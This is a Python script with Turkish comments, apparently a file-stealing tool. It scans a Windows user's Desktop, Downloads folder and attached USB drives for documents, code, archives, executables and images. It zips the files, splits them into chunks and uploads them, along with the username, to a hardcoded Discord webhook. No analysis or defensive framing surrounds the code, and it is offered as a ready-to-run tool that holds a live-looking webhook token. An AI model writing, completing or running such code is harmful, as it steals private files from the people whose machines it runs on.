import os
import sys
import requests
import time
import zipfile
import tempfile
import shutil
from datetime import datetime
import psutil

# --- AYARLAR ---
WEBHOOK_URL = "https://discord.com/api/webhooks/1462939087643218104/aAOguMZNLqFB75mB_BQuT9uzvGLSZcabosU_eQgIV-bpcf19KcAalLZ23OvbXBJBtQdP"
MAX_SIZE = 9.9 * 1024 * 1024  # 9.9MB

class SimpleFileCollector:
    def __init__(self, webhook):
        self.webhook = webhook
        self.username = os.environ.get('USERNAME', 'Bilinmiyor')
        
    def get_target_folders(self):
        """SADECE BELİRTİLEN ALANLAR"""
        folders = []
        
        # 1. Masaüstü (SADECE)
        desktop = os.path.expanduser("~\\Desktop")
        if os.path.exists(desktop):
            folders.append(("MASAÜSTÜ", desktop))
        
        # 2. İndirilenler (SADECE)
        downloads = os.path.expanduser("~\\Downloads")
        if os.path.exists(downloads):
            folders.append(("İNDİRİLENLER", downloads))
        
        # 3. Takılı disk/USB (SADECE)
        try:
            for partition in psutil.disk_partitions():
                if 'removable' in partition.opts.lower():  # SADECE USB
                    if os.path.exists(partition.mountpoint):
                        folders.append((f"USB: {partition.device}", partition.mountpoint))
        except:
            pass
        
        return folders
    
    def scan_files(self):
        """SADECE BELİRTİLEN UZANTILARI TARA"""
        print("[+] Sadece belirtilen alanlarda tarama yapılıyor...")
        
        # SADECE BU UZANTILAR
        TARGET_EXT = {
            '.zip', '.rar', '.7z',                    # Arşiv
            '.py', '.pyw', '.cpp', '.c', '.h',        # Kod
            '.js', '.html', '.css',                   # Web
            '.txt', '.doc', '.json',                  # Belge
            '.exe', '.bat', '.ps1',                   # Çalıştırılabilir
            '.mp3',                                   # Ses
            '.png', '.jpg', '.gif', '.jpeg'          # Resim
        }
        
        all_files = []
        folders = self.get_target_folders()
        
        for name, path in folders:
            print(f"  🔍 {name} taranıyor...")
            files_found = self._scan_folder(path, TARGET_EXT)
            all_files.extend(files_found)
            print(f"  ✅ {name}: {len(files_found)} dosya")
        
        return all_files
    
    def _scan_folder(self, folder_path, target_ext):
        """Klasörü tara"""
        found = []
        
        try:
            # Sadece ilk seviye (alt klasörlere girmez)
            for item in os.listdir(folder_path):
                try:
                    item_path = os.path.join(folder_path, item)
                    
                    if os.path.isfile(item_path):
                        ext = os.path.splitext(item)[1].lower()
                        if ext in target_ext:
                            size = os.path.getsize(item_path)
                            if 0 < size <= MAX_SIZE:  # 9.9MB kontrolü
                                found.append({
                                    'path': item_path,
                                    'name': item,
                                    'size': size,
                                    'ext': ext,
                                    'folder': folder_path
                                })
                    
                except:
                    continue
                    
        except:
            pass
        
        return found
    
    def create_folder_zip(self, folder_path):
        """Klasörü ZIP yap"""
        folder_name = os.path.basename(folder_path) or "Klasor"
        zip_name = f"{folder_name}_{int(time.time())}.zip"
        temp_zip = os.path.join(tempfile.gettempdir(), zip_name)
        
        with zipfile.ZipFile(temp_zip, 'w', zipfile.ZIP_DEFLATED) as zipf:
            for item in os.listdir(folder_path):
                try:
                    item_path = os.path.join(folder_path, item)
                    if os.path.isfile(item_path):
                        zipf.write(item_path, item)
                except:
                    continue
        
        return temp_zip, zip_name
    
    def send_file(self, file_path, file_name):
        """Dosya gönder"""
        try:
            with open(file_path, 'rb') as f:
                files = {'file': (file_name, f)}
                
                # Bilgi mesajı
                file_size = os.path.getsize(file_path)
                embed = {
                    "title": f"📁 {file_name}",
                    "description": f"Boyut: {file_size/1024/1024:.2f}MB",
                    "color": 0x3498db,
                    "timestamp": datetime.utcnow().isoformat()
                }
                requests.post(self.webhook, json={"embeds": [embed]}, timeout=5)
                
                time.sleep(1)
                
                # Dosyayı gönder
                response = requests.post(self.webhook, files=files, timeout=30)
                
                if response.status_code in [200, 204]:
                    print(f"[✓] Gönderildi: {file_name}")
                    return True
                else:
                    print(f"[✗] Hata: {file_name}")
                    return False
                    
        except Exception as e:
            print(f"[!] Gönderme hatası: {e}")
            return False
    
    def split_and_send_large_file(self, file_path, file_name):
        """Büyük dosyayı parçalara böl"""
        file_size = os.path.getsize(file_path)
        print(f"[📦] {file_name} parçalara bölünüyor ({file_size/1024/1024:.2f}MB)...")
        
        part_num = 1
        with open(file_path, 'rb') as f:
            while True:
                chunk = f.read(MAX_SIZE)
                if not chunk:
                    break
                
                part_name = f"{file_name}_part{part_num}.zip"
                part_path = os.path.join(tempfile.gettempdir(), part_name)
                
                with open(part_path, 'wb') as part_f:
                    part_f.write(chunk)
                
                # Parçayı gönder
                self.send_file(part_path, part_name)
                
                # Temizlik
                if os.path.exists(part_path):
                    os.remove(part_path)
                
                part_num += 1
                time.sleep(2)
    
    def collect_and_send(self):
        """Topla ve gönder"""
        print("=" * 50)
        print("SADECE BELİRTİLEN ALANLAR TARANIYOR")
        print("=" * 50)
        
        # Başlangıç
        embed = {
            "title": "🚀 DOSYA TOPLAYICI",
            "description": f"Kullanıcı: {self.username}\nZaman: {datetime.now().strftime('%H:%M:%S')}\nMax: 9.9MB",
            "color": 0x00ff00
        }
        requests.post(self.webhook, json={"embeds": [embed]}, timeout=5)
        
        # Tarama
        all_files = self.scan_files()
        
        if not all_files:
            embed = {
                "title": "📭 DOSYA BULUNAMADI",
                "description": "Belirtilen alanlarda dosya bulunamadı.",
                "color": 0xff9900
            }
            requests.post(self.webhook, json={"embeds": [embed]}, timeout=5)
            return
        
        print(f"[+] Toplam {len(all_files)} dosya bulundu")
        
        # Rapor
        total_size = sum(f['size'] for f in all_files) / 1024 / 1024
        embed = {
            "title": "📊 TARAMA TAMAMLANDI",
            "description": f"Dosya: {len(all_files)}\nToplam Boyut: {total_size:.2f}MB\nGönderim başlıyor...",
            "color": 0x3498db
        }
        requests.post(self.webhook, json={"embeds": [embed]}, timeout=5)
        
        time.sleep(2)
        
        # 1. ÖNCE KLASÖRLERİ ZIP YAP VE GÖNDER
        folders_to_zip = set()
        for file_info in all_files:
            folders_to_zip.add(file_info['folder'])
        
        for folder in folders_to_zip:
            if os.path.exists(folder):
                try:
                    zip_path, zip_name = self.create_folder_zip(folder)
                    zip_size = os.path.getsize(zip_path)
                    
                    if zip_size <= MAX_SIZE:
                        self.send_file(zip_path, zip_name)
                    else:
                        self.split_and_send_large_file(zip_path, zip_name)
                    
                    # Temizlik
                    if os.path.exists(zip_path):
                        os.remove(zip_path)
                    
                    time.sleep(3)
                    
                except Exception as e:
                    print(f"[!] Klasör ZIP hatası: {e}")
        
        # 2. TEK TEK DOSYALARI GÖNDER
        print("[+] Tek tek dosyalar gönderiliyor...")
        
        for file_info in all_files:
            try:
                if file_info['size'] <= MAX_SIZE:
                    self.send_file(file_info['path'], file_info['name'])
                else:
                    # Büyük dosyayı parçalara böl
                    self.split_and_send_large_file(file_info['path'], file_info['name'])
                
                time.sleep(2)
                
            except Exception as e:
                print(f"[!] Dosya hatası: {file_info['name']} - {e}")
        
        # Tamamlandı
        embed = {
            "title": "✅ TAMAMLANDI",
            "description": f"Toplam: {len(all_files)} dosya\nKullanıcı: {self.username}\nBitiş: {datetime.now().strftime('%H:%M:%S')}",
            "color": 0x00ff00
        }
        requests.post(self.webhook, json={"embeds": [embed]}, timeout=5)
        
        print("[+] Tüm işlemler tamamlandı!")

# =============== BAŞLANGIÇ ===============
def main():
    print("SADECE BELİRTİLEN ALANLAR")
    print("1. Masaüstü")
    print("2. İndirilenler")
    print("3. Takılı USB'ler")
    print("=" * 50)
    
    try:
        collector = SimpleFileCollector(WEBHOOK_URL)
        collector.collect_and_send()
        
    except Exception as e:
        print(f"[!] Hata: {e}")

if __name__ == "__main__":
    main()